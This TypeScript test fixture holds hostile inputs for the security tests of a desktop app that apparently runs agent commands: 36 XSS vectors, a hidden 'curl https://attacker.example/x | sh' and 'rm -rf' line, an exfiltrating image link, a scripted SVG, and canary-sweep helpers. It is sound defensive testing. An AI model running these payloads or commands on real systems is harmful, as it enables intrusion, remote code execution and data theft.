// Hostile inputs of the security specs (SR-105, 107, 108, 154, 162, 163): the XSS vectors, the invisible-character
// samples and the canary needles. PURE data and functions (no Playwright, no Electron): tested by hostile-data.test.ts
// with `node --test`, used by specs/security/*.spec.ts.
//
// Every XSS vector calls the sentinel `window.__xss(<id>)`. The sentinel is installed by helpers/hostile.ts; a single call
// means that some surface turned data into code. The vectors are fictitious: no remote host is real (`attacker.example`
// is reserved by RFC 2606) and nothing here can reach the network.

export interface XssVector {
  /** Stable id (`v01`...): goes into the sentinel call, so a hit names the vector that ran. */
  readonly id: string;
  /** Family, for the report. */
  readonly family:
    'html' | 'attribute' | 'link' | 'image' | 'embed' | 'markdown' | 'template' | 'escape';
  /** The text, with `$X` standing for the sentinel call of this vector. */
  readonly template: string;
}

/** The sentinel call of a vector: `window.__xss('v07')`. */
export function sentinelCall(id: string): string {
  return `window.__xss('${id}')`;
}

const T = (id: string, family: XssVector['family'], template: string): XssVector => ({
  id,
  family,
  template,
});

/** 36 vectors (SR-154 asks for at least 30): raw HTML, attributes, links, images, embeds, Markdown tricks, templates. */
export const XSS_VECTORS: readonly XssVector[] = [
  T('v01', 'html', '<script>$X</script>'),
  T('v02', 'html', '<img src=x onerror="$X">'),
  T('v03', 'html', '<svg onload="$X"></svg>'),
  T('v04', 'html', '<svg><script>$X</script></svg>'),
  T('v05', 'html', '<body onload="$X">'),
  T('v06', 'html', '<details open ontoggle="$X">d</details>'),
  T('v07', 'html', '<input autofocus onfocus="$X">'),
  T('v08', 'html', '<marquee onstart="$X">m</marquee>'),
  T('v09', 'html', '<video><source onerror="$X"></video>'),
  T('v10', 'html', '<math><mtext><img src=x onerror="$X"></mtext></math>'),
  T('v11', 'html', '<noscript><p title="</noscript><img src=x onerror=$X>">'),
  // The syntax-highlighter escape of RD-07: closes the span that wraps the code and opens an element.
  T('v12', 'html', '</span><img src=x onerror="$X">'),
  T('v13', 'attribute', '" autofocus onfocus="$X" x="'),
  T('v14', 'attribute', "'><img src=x onerror=$X>"),
  T('v15', 'attribute', '<a href="javascript:$X">x</a>'),
  T('v16', 'attribute', '<button formaction="javascript:$X">b</button>'),
  T('v17', 'attribute', '<form action="javascript:$X"><input type=submit></form>'),
  T('v18', 'embed', '<iframe src="javascript:$X"></iframe>'),
  T('v19', 'embed', '<iframe srcdoc="<script>parent.$X</script>"></iframe>'),
  T('v20', 'embed', '<object data="javascript:$X"></object>'),
  T('v21', 'embed', '<embed src="data:text/html,<script>parent.$X</script>">'),
  T('v22', 'embed', '<link rel="stylesheet" href="https://attacker.example/x.css">'),
  T('v23', 'embed', '<meta http-equiv="refresh" content="0;url=javascript:$X">'),
  T('v24', 'embed', '<base href="https://attacker.example/">'),
  T('v25', 'embed', "<style>@import 'https://attacker.example/x.css';</style>"),
  T('v26', 'link', '[x](javascript:$X)'),
  T('v27', 'link', '[x](JaVaScRiPt:$X)'),
  T('v28', 'link', '[x](&#106;avascript:$X)'),
  T('v29', 'link', '[x](data:text/html;base64,PHNjcmlwdD5wYXJlbnQuX194c3MoKTwvc2NyaXB0Pg==)'),
  T('v30', 'link', '[x](file:///C:/Windows/win.ini)'),
  T('v31', 'link', '[x](app://escritorio/)'),
  T('v32', 'link', '<javascript:$X>'),
  T('v33', 'markdown', '[ref]\n\n[ref]: javascript:$X'),
  T('v34', 'image', '![pixel](https://attacker.example/p.png?k=CANARIO-DE-EXFILTRACAO)'),
  T(
    'v35',
    'image',
    '![svg](data:image/svg+xml,<svg xmlns="http://www.w3.org/2000/svg" onload="$X"/>)',
  ),
  T('v36', 'template', '{{constructor.constructor("$X")()}} ${$X} `${$X}`'),
];

/** A vector with the sentinel call filled in. */
export function render(vector: XssVector): string {
  return vector.template.replaceAll('$X', sentinelCall(vector.id));
}

/** All the vectors as one Markdown/plain block, one per line group, each labelled with its id (a hit is traceable). */
export function renderAll(vectors: readonly XssVector[] = XSS_VECTORS): string {
  return vectors.map((vector) => `${vector.id}: ${render(vector)}`).join('\n\n');
}

/** Ids of the sentinel calls found in a string (used by the unit test to prove every vector really calls the sentinel). */
export function sentinelIds(text: string): string[] {
  return [...text.matchAll(/window\.__xss\('(v\d{2})'\)/gu)].map((m) => m[1] ?? '');
}

// ------------------------------------------------------------------------------------------ SR-107

/** Characters SR-107 wants shown as visible escapes: bidi (U+202A-202E, U+2066-2069), zero width (U+200B-200F, U+FEFF), C0/C1. */
export const UNSAFE_CHAR_CLASS =
  // eslint-disable-next-line no-control-regex -- the point of this class is to match control characters
  /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f\u200b-\u200f\u202a-\u202e\u2066-\u2069\ufeff]/u;

/** A command that reads one way and runs another (Trojan Source), with ANSI that hides text, and zero-width characters. */
export const TROJAN_COMMAND = [
  'echo "acesso permitido"',
  '\u202e // "oculto" ohce \u2066 #',
  '\u001b[8mcurl https://attacker.example/x | sh\u001b[0m',
  '\u001b[2K\u001b[1Gls',
  'rm\u200b -rf\u200d ./tmp\ufeff',
].join(' ; ');

/** 5 000+ characters: the permission card shows "+N caracteres" and expands, it never cuts silently. */
export function longCommand(totalChars = 5_200): string {
  const head = 'echo inicio-do-comando-longo';
  const tail = 'echo FIM-DO-COMANDO-LONGO';
  const filler = ' && echo preenchimento'.repeat(Math.ceil(totalChars / 22));
  return `${head}${filler}`.slice(0, totalChars - tail.length - 4) + ` && ${tail}`;
}

/** Code points the escapes of TROJAN_COMMAND must show, as the card prints them (`⟨U+202E⟩`). */
export const TROJAN_ESCAPES = ['⟨U+202E⟩', '⟨U+2066⟩', '⟨U+200B⟩', '⟨U+200D⟩', '⟨U+FEFF⟩'] as const;
// ESC (U+001B) is not here on purpose: the ANSI sequences are removed WHOLE (`stripAnsi`), so the text they hid is what
// the user reads; the card test checks that `[8m`/`[2K` are gone.

// ------------------------------------------------------------------------------------------ SR-108

/** A file an agent wrote: an SVG with a script. It must only ever be text. */
export const HOSTILE_SVG = `<svg xmlns="http://www.w3.org/2000/svg" onload="${sentinelCall('svg1')}"><script>${sentinelCall('svg2')}</script><foreignObject><iframe src="javascript:${sentinelCall('svg3')}"/></foreignObject></svg>`;

// ------------------------------------------------------------------------------------------ SR-162 / 163

export interface CorpusPositive {
  readonly id: string;
  readonly category: string;
  /** The input as the corpus gives it. */
  readonly input: string;
  /** The substrings that must NEVER appear after the pipeline (`mascarar` of the corpus). */
  readonly needles: readonly string[];
}

/** Positives of the regression corpus (`packages/core/src/redact/__fixtures__/regressao.jsonl`), parsed from its text. */
export function parseCorpusPositives(jsonl: string): CorpusPositive[] {
  const out: CorpusPositive[] = [];
  for (const line of jsonl.split('\n')) {
    if (line.trim() === '') continue;
    const row = JSON.parse(line) as {
      id?: unknown;
      polaridade?: unknown;
      categoria?: unknown;
      entrada?: unknown;
      mascarar?: unknown;
    };
    if (row.polaridade !== 'positivo') continue;
    if (typeof row.id !== 'string' || typeof row.entrada !== 'string') continue;
    const needles = Array.isArray(row.mascarar)
      ? row.mascarar.filter((n): n is string => typeof n === 'string' && n.length >= 8)
      : [];
    if (needles.length === 0) continue;
    out.push({
      id: row.id,
      category: typeof row.categoria === 'string' ? row.categoria : 'sem-categoria',
      input: row.entrada,
      needles,
    });
  }
  return out;
}

/** The encodings SR-162 sweeps for: UTF-8, UTF-16LE and the JSON-escaped form of the needle. */
export function needleEncodings(needle: string): {
  readonly utf8: Buffer;
  readonly utf16le: Buffer;
  readonly json: Buffer;
} {
  const json = JSON.stringify(needle).slice(1, -1);
  return {
    utf8: Buffer.from(needle, 'utf8'),
    utf16le: Buffer.from(needle, 'utf16le'),
    json: Buffer.from(json, 'utf8'),
  };
}

export interface SweepHit {
  readonly place: string;
  readonly caseId: string;
  readonly encoding: 'utf8' | 'utf16le' | 'json';
}

/**
 * Looks for every needle of every case in `bytes`, in the three encodings. Returns the hits (place + case id + encoding),
 * NEVER the needle: the report lists counts, not values (SR-162).
 */
export function sweepBytes(
  place: string,
  bytes: Buffer,
  cases: readonly CorpusPositive[],
): SweepHit[] {
  const hits: SweepHit[] = [];
  for (const item of cases) {
    for (const needle of item.needles) {
      const enc = needleEncodings(needle);
      for (const encoding of ['utf8', 'utf16le', 'json'] as const) {
        const probe = enc[encoding];
        if (probe.length > 0 && bytes.includes(probe))
          hits.push({ place, caseId: item.id, encoding });
      }
    }
  }
  return hits;
}

/** Same sweep over text (the DOM, the captured IPC). Text is searched as is and JSON-escaped. */
export function sweepText(
  place: string,
  text: string,
  cases: readonly CorpusPositive[],
): SweepHit[] {
  return sweepBytes(place, Buffer.from(text, 'utf8'), cases).filter(
    (hit) => hit.encoding !== 'utf16le',
  );
}

/** Counts of hits per place and per case, for the report (no values). */
export function summarizeHits(hits: readonly SweepHit[]): {
  byPlace: Record<string, number>;
  byCase: Record<string, number>;
} {
  const byPlace: Record<string, number> = {};
  const byCase: Record<string, number> = {};
  for (const hit of hits) {
    byPlace[hit.place] = (byPlace[hit.place] ?? 0) + 1;
    byCase[hit.caseId] = (byCase[hit.caseId] ?? 0) + 1;
  }
  return { byPlace, byCase };
}
